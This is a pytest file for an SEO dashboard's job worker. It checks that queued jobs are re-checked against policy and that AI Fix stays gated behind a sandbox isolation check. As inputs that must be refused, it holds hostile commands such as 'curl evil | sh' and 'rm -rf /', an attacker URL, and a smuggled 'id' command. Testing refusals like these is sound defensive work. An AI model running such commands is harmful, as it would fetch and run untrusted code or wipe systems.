"""The worker re-checks every job when it runs: new and legacy jobs obey the same policy,
and AI Fix stays off for team users until the sandbox isolation check passes."""
import json
import time

import pytest
from conftest import make_project
from savoir_dashboard import config, db, jobs, models, worker
from savoir_dashboard.engine import ai_runtime

IMAGE = "savoir-seo:test"
PRESET_CONN = {"repo": "https://github.com/example/site.git", "base_branch": "main", "preset": "npm", "output_dir": "dist"}


class FakeSandbox:
    calls: list = []

    def __init__(self, *a, **k):
        self.configured = True

    def run(self, *a, **k):
        FakeSandbox.calls.append((a, k))
        raise AssertionError("the sandbox must not be used for a refused job")

    def cancel(self, job_id):
        pass

    def forget(self, job_id):
        pass


@pytest.fixture()
def sandbox_env(env, monkeypatch):
    monkeypatch.setenv("SAVOIR_SEO_SANDBOX_URL", "http://sandboxd.invalid:8765")
    config.reset_settings()
    FakeSandbox.calls = []
    monkeypatch.setattr("savoir_dashboard.sandbox.client.SandboxClient", FakeSandbox)
    yield


def _publish(conn, *, available=True, check_passed=None, profile="prof-a", checked_profile=None):
    ai_runtime.publish(conn, ai_runtime.STATUS_KEY, {"at": time.time(), "configured": True, "sandbox": {
        "ok": True, "image": IMAGE, "profile": profile,
        "ai": {"available": available, "auth": "api_key" if available else None, "reason": "no key"}}})
    if check_passed is not None:
        ai_runtime.publish(conn, ai_runtime.CHECK_KEY, {"passed": check_passed, "at": time.time(), "image": IMAGE,
                                                        "profile": checked_profile or profile, "results": []})


def _finding(conn, pid):
    run = conn.execute("INSERT INTO runs(project_id, mode, url, status, started_at) VALUES (?, 'site', 'u', 'succeeded', ?)",
                       (pid, db.now())).lastrowid
    return conn.execute("INSERT INTO findings(run_id, project_id, fingerprint, check_id, category, severity, title, message, "
                        "fix_policy) VALUES (?,?,'fp1','canonical-wrong-host','Technical','High','t','m','auto')", (run, pid)).lastrowid


def _connection(conn, pid, cfg, kind="git"):
    conn.execute("UPDATE connections SET kind=?, config_json=? WHERE project_id=?", (kind, json.dumps(cfg), pid))


def _queue(conn, pid, kind, params, user_id):
    """Insert directly, as an older release (or a manual edit) would, bypassing the web checks."""
    return conn.execute("INSERT INTO jobs(project_id, kind, status, params_json, created_by, created_at) "
                        "VALUES (?,?, 'queued', ?,?,?)", (pid, kind, json.dumps(params), user_id, db.now())).lastrowid


def _run(conn, job_id):
    job = jobs.claim(conn, "test-worker")
    assert job["id"] == job_id
    worker.run_one(conn, job)
    return conn.execute("SELECT * FROM jobs WHERE id=?", (job_id,)).fetchone()


def _items(conn, job_id):
    return conn.execute("SELECT state, message, origin FROM fix_items WHERE job_id=?", (job_id,)).fetchall()


def test_legacy_free_text_connection_never_runs(sandbox_env, conn, users):
    pid = make_project(conn, users, "alice")
    _connection(conn, pid, {"repo": "https://github.com/x/y.git", "install_command": "curl evil | sh",
                            "build_command": "npm run build", "output_dir": "dist"})
    _publish(conn, check_passed=True)
    fid = _finding(conn, pid)
    jid = _queue(conn, pid, "fix", {"finding_ids": [fid]}, users["admin"])
    job = _run(conn, jid)
    assert job["status"] == "failed" and "no longer run" in job["message"]
    assert [i["state"] for i in _items(conn, jid)] == ["blocked"]
    assert FakeSandbox.calls == []


def test_queued_job_with_command_parameters_is_refused(sandbox_env, conn, users):
    pid = make_project(conn, users, "alice")
    _connection(conn, pid, PRESET_CONN)
    _publish(conn, check_passed=True)
    fid = _finding(conn, pid)
    jid = _queue(conn, pid, "fix", {"finding_ids": [fid], "build_command": "rm -rf /"}, users["admin"])
    job = _run(conn, jid)
    assert job["status"] == "failed" and "Refused by policy" in job["message"]
    items = _items(conn, jid)
    assert items and items[0]["state"] == "blocked" and items[0]["origin"] == "policy"
    assert FakeSandbox.calls == []


def test_team_user_fix_waits_for_isolation_check(sandbox_env, conn, users, monkeypatch):
    pid = make_project(conn, users, "alice")
    models.set_member(conn, pid, users["bob"], "editor")
    _connection(conn, pid, PRESET_CONN)
    fid = _finding(conn, pid)
    _publish(conn, check_passed=False)
    jid = _queue(conn, pid, "fix", {"finding_ids": [fid]}, users["bob"])
    job = _run(conn, jid)
    assert job["status"] == "failed" and "disabled for team users" in job["message"]
    # A pass for a different image does not count.
    ai_runtime.publish(conn, ai_runtime.CHECK_KEY, {"passed": True, "at": time.time(), "image": "old:image", "results": []})
    jid = _queue(conn, pid, "fix", {"finding_ids": [fid]}, users["bob"])
    assert "disabled for team users" in _run(conn, jid)["message"]
    # With a current pass the job reaches the fix engine with the preset and the sandbox.
    _publish(conn, check_passed=True)
    seen = {}

    def fake_run_fix(ctx):
        seen["preset"], seen["sandbox"] = ctx.git_conn.preset, ctx.sandbox
        return {"items": [], "summary": "stub"}

    monkeypatch.setattr("savoir_dashboard.engine.fix.run_fix", fake_run_fix)
    jid = _queue(conn, pid, "fix", {"finding_ids": [fid]}, users["bob"])
    assert _run(conn, jid)["status"] == "succeeded"
    assert seen["preset"] == "npm" and isinstance(seen["sandbox"], FakeSandbox)


def test_no_sandbox_means_no_ai_fix_even_for_admins(env, conn, users):
    pid = make_project(conn, users, "alice")
    _connection(conn, pid, PRESET_CONN)
    fid = _finding(conn, pid)
    jid = _queue(conn, pid, "fix", {"finding_ids": [fid]}, users["admin"])
    job = _run(conn, jid)
    assert job["status"] == "failed" and "AI Fix is off" in job["message"]


def test_diagnose_only_fix_needs_no_sandbox(env, conn, users):
    pid = make_project(conn, users, "alice")
    fid = _finding(conn, pid)
    jid = _queue(conn, pid, "fix", {"finding_ids": [fid]}, users["alice"])
    assert _run(conn, jid)["status"] == "succeeded"
    assert [(i["state"], i["origin"]) for i in _items(conn, jid)] == [("blocked", "no_connector")]


def test_editor_removed_after_queueing_is_refused(sandbox_env, conn, users):
    pid = make_project(conn, users, "alice")
    models.set_member(conn, pid, users["bob"], "editor")
    _connection(conn, pid, PRESET_CONN)
    _publish(conn, check_passed=True)
    fid = _finding(conn, pid)
    jid = _queue(conn, pid, "fix", {"finding_ids": [fid]}, users["bob"])
    models.set_member(conn, pid, users["bob"], None)
    assert "no longer an editor" in _run(conn, jid)["message"]


def test_push_policy(sandbox_env, conn, users):
    pid = make_project(conn, users, "alice")
    models.set_member(conn, pid, users["bob"], "editor")
    fix_failed = conn.execute("INSERT INTO jobs(project_id, kind, status, params_json, created_at) VALUES (?, 'fix', 'failed', '{}', ?)",
                              (pid, db.now())).lastrowid
    jid = _queue(conn, pid, "push", {"fix_job_id": fix_failed}, users["bob"])
    assert "Only a project owner" in _run(conn, jid)["message"]
    jid = _queue(conn, pid, "push", {"fix_job_id": fix_failed}, users["alice"])
    assert "finished fix job" in _run(conn, jid)["message"]
    jid = _queue(conn, pid, "push", {"fix_job_id": fix_failed, "refspec": "+main:main"}, users["alice"])
    assert "exactly one fix job id" in _run(conn, jid)["message"]


def test_audit_policy(env, conn, users):
    pid = make_project(conn, users, "alice")
    jid = _queue(conn, pid, "audit", {"mode": "page", "simulate_missing_browser": True}, users["alice"])
    assert "Only administrators" in _run(conn, jid)["message"]
    jid = _queue(conn, pid, "audit", {"mode": "page", "url": "https://attacker.example/"}, users["alice"])
    assert "not on the project's website origin" in _run(conn, jid)["message"]
    jid = _queue(conn, pid, "audit", {"mode": "page", "command": "id"}, users["alice"])
    assert "does not accept" in _run(conn, jid)["message"]


def test_web_gate_for_ai_fix(sandbox_env, browser_for, conn, users):
    pid = make_project(conn, users, "alice")
    models.set_member(conn, pid, users["bob"], "editor")
    _connection(conn, pid, PRESET_CONN)
    fid = _finding(conn, pid)
    run_id = conn.execute("SELECT run_id FROM findings WHERE id=?", (fid,)).fetchone()[0]
    _publish(conn, check_passed=False)
    bob, admin = browser_for("bob"), browser_for("admin")
    page = bob.get(f"/projects/{pid}/runs/{run_id}").text
    assert "disabled for team users" in page and "Fix selected with AI" not in page
    assert bob.post(f"/projects/{pid}/fixes", {"finding_id": str(fid)}, page=f"/projects/{pid}").status_code == 403
    assert admin.post(f"/projects/{pid}/fixes", {"finding_id": str(fid)}, page=f"/projects/{pid}").status_code == 303
    conn.execute("UPDATE jobs SET status='cancelled'")
    _publish(conn, check_passed=True)
    assert bob.post(f"/projects/{pid}/fixes", {"finding_id": str(fid)}, page=f"/projects/{pid}").status_code == 303
    # No Claude credential: unavailable for everyone.
    conn.execute("UPDATE jobs SET status='cancelled'")
    _publish(conn, available=False, check_passed=True)
    assert admin.post(f"/projects/{pid}/fixes", {"finding_id": str(fid)}, page=f"/projects/{pid}").status_code == 403


def test_web_app_without_sandbox_setting_uses_the_worker_status(env, browser_for, conn, users):
    """In Docker only the worker has SAVOIR_SEO_SANDBOX_URL; the web app reads the published status."""
    assert not config.settings().sandbox_configured
    pid = make_project(conn, users, "alice")
    models.set_member(conn, pid, users["bob"], "editor")
    _connection(conn, pid, PRESET_CONN)
    fid = _finding(conn, pid)
    bob = browser_for("bob")
    assert bob.post(f"/projects/{pid}/fixes", {"finding_id": str(fid)}, page=f"/projects/{pid}").status_code == 403
    _publish(conn, check_passed=True)
    assert bob.post(f"/projects/{pid}/fixes", {"finding_id": str(fid)}, page=f"/projects/{pid}").status_code == 303
    # A worker reporting "not configured" closes the gate again.
    conn.execute("UPDATE jobs SET status='cancelled'")
    ai_runtime.publish(conn, ai_runtime.STATUS_KEY, {"at": time.time(), "configured": False, "sandbox": {}})
    assert bob.post(f"/projects/{pid}/fixes", {"finding_id": str(fid)}, page=f"/projects/{pid}").status_code == 403


def test_a_changed_sandbox_profile_needs_a_new_check(sandbox_env, conn, users):
    """Same image tag, but new image content or a new container spec: the old pass no longer counts."""
    _publish(conn, check_passed=True, profile="prof-b", checked_profile="prof-a")
    assert not ai_runtime.isolation_check(conn)["current"]
    bob = models.user_by_id(conn, users["bob"])
    from savoir_dashboard import policy
    with pytest.raises(policy.PolicyError, match="disabled for team users"):
        policy.ai_fix_gate(conn, bob)
    _publish(conn, check_passed=True, profile="prof-b")
    assert ai_runtime.isolation_check(conn)["current"]
    policy.ai_fix_gate(conn, bob)
